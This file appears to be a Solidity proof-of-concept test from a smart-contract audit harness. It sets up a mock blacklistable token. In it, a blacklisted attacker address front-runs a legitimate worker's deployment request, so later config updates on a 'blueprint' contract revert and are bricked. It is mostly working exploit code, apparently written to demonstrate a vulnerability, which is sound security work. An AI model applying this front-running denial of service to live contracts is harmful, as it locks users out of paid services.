// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract BlacklistToken_9120_L03_r2 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => bool) public blacklisted;
    uint256 public totalSupply;

    function mint(address to, uint256 amt) external { balanceOf[to] += amt; totalSupply += amt; }
    function approve(address sp, uint256 amt) external returns (bool) { allowance[msg.sender][sp] = amt; return true; }
    function setBlacklisted(address a, bool b) external { blacklisted[a] = b; }
    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        require(!blacklisted[from] && !blacklisted[to], "blacklisted");
        require(balanceOf[from] >= amt, "bal");
        require(allowance[from][msg.sender] >= amt, "allow");
        balanceOf[from] -= amt; balanceOf[to] += amt;
        allowance[from][msg.sender] -= amt;
        return true;
    }
}

contract Exploit_9120_L03_r2 is ExhibitHarness {
    BlacklistToken_9120_L03_r2 blt;
    address user = makeAddr("user");
    address legitWorker = makeAddr("legitWorker");
    address attacker;

    function _setup() internal {
        attacker = makeAddr("attacker");
        blt = new BlacklistToken_9120_L03_r2();
        blt.mint(user, 1_000e18);
        blueprint.addPaymentAddress(address(blt));
        blueprint.setCreateAgentTokenCost(address(blt), 10e18);
        blueprint.setUpdateCreateAgentTokenCost(address(blt), 5e18);
        vm.prank(user);
        blt.approve(address(blueprint), type(uint256).max);
        _measureToken(address(blt));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);
    }

    function _createAgent(bytes32 pid) internal returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(blt));
    }

    function _update(bytes32 pid, bytes32 rid, string memory cfg) internal returns (bool ok) {
        vm.prank(user);
        (ok,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.updateWorkerDeploymentConfig.selector, address(blt), pid, rid, cfg)
        );
    }

    function exploit() internal override {
        _setup();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 rid1 = _createAgent(pid1);
        bytes32 rid2 = _createAgent(pid2);

        // probe 1: legitimate flow on request 1 succeeds (probe as the deployment owner)
        vm.prank(legitWorker);
        blueprint.submitDeploymentRequest(pid1, rid1);
        vm.startPrank(user);
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(blueprint.updateWorkerDeploymentConfig.selector, address(blt), pid1, rid1, "cfg1"));
        vm.stopPrank();
        assertTrue(_update(pid1, rid1, "cfg1"), "probe1 failed");

        // attacker (blacklisted address) front-runs the legit worker on request 2
        blt.setBlacklisted(attacker, true);
        vm.prank(attacker);
        blueprint.setWorkerPublicKey("pk");
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, rid2);

        // probe 2: fresh update on request 2 now reverts (fee transfer to blacklisted worker)
        vm.startPrank(user);
        _probe("updateConfig", address(blueprint), abi.encodeWithSelector(blueprint.updateWorkerDeploymentConfig.selector, address(blt), pid2, rid2, "cfg2"));
        vm.stopPrank();
        assertFalse(_update(pid2, rid2, "cfg2"), "update should be bricked by blacklisted worker");
    }
}

